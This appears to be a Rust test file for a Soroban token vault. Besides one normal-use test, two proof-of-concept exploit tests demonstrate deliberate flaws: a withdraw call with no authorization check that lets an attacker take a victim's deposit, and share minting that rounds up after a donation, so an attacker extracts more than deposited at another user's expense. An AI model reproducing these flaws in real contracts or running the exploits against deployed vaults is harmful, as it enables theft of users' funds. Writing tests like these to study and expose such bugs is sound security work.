extern crate std;
use super::*;
use soroban_sdk::testutils::Address as _;
use soroban_sdk::token::{StellarAssetClient, TokenClient};

struct Ctx<'a> {
    env: Env,
    vault: VaultClient<'a>,
    token: TokenClient<'a>,
    mint: StellarAssetClient<'a>,
}

fn setup<'a>() -> Ctx<'a> {
    let env = Env::default();
    env.mock_all_auths();
    let admin = Address::generate(&env);
    let sac = env.register_stellar_asset_contract_v2(admin);
    let vault_id = env.register(Vault, (sac.address(),));
    Ctx {
        vault: VaultClient::new(&env, &vault_id),
        token: TokenClient::new(&env, &sac.address()),
        mint: StellarAssetClient::new(&env, &sac.address()),
        env,
    }
}

#[test]
fn normal_use_pays_back_exactly() {
    let c = setup();
    let alice = Address::generate(&c.env);
    c.mint.mint(&alice, &1_000);
    let shares = c.vault.deposit(&alice, &1_000);
    assert_eq!(shares, 1_000);
    assert_eq!(c.vault.withdraw(&alice, &shares, &alice), 1_000);
    assert_eq!(c.token.balance(&alice), 1_000);
}

#[test]
fn bug1_anyone_can_withdraw_for_someone_else() {
    let c = setup();
    let victim = Address::generate(&c.env);
    let attacker = Address::generate(&c.env);
    c.mint.mint(&victim, &1_000);
    c.vault.deposit(&victim, &1_000);

    // From here on no signatures are provided at all.
    c.env.mock_auths(&[]);
    // Control: a call that does check auth is rejected.
    assert!(c.vault.try_deposit(&attacker, &1).is_err());
    // The buggy call goes through and pays the attacker.
    let stolen = c.vault.withdraw(&victim, &1_000, &attacker);
    assert_eq!(stolen, 1_000);
    assert_eq!(c.token.balance(&attacker), 1_000);
    assert_eq!(c.vault.balance(&victim), 0);
}

#[test]
fn bug2_rounding_up_mints_more_value_than_paid() {
    let c = setup();
    let alice = Address::generate(&c.env);
    let attacker = Address::generate(&c.env);
    let donor = Address::generate(&c.env);
    c.mint.mint(&alice, &1_000);
    c.vault.deposit(&alice, &1_000);
    // Donation (or accrued yield): a share is now worth 10 tokens.
    c.mint.mint(&donor, &9_000);
    c.token.transfer(&donor, &c.vault.address, &9_000);

    c.mint.mint(&attacker, &11);
    let minted = c.vault.deposit(&attacker, &11);
    assert_eq!(minted, 2); // correct (round down) would be 1
    let out = c.vault.withdraw(&attacker, &minted, &attacker);
    assert!(out > 11, "attacker got {out} for 11");
    // The loss lands on Alice.
    let alice_out = c.vault.withdraw(&alice, &1_000, &alice);
    assert!(alice_out < 10_000, "alice got {alice_out}");
}
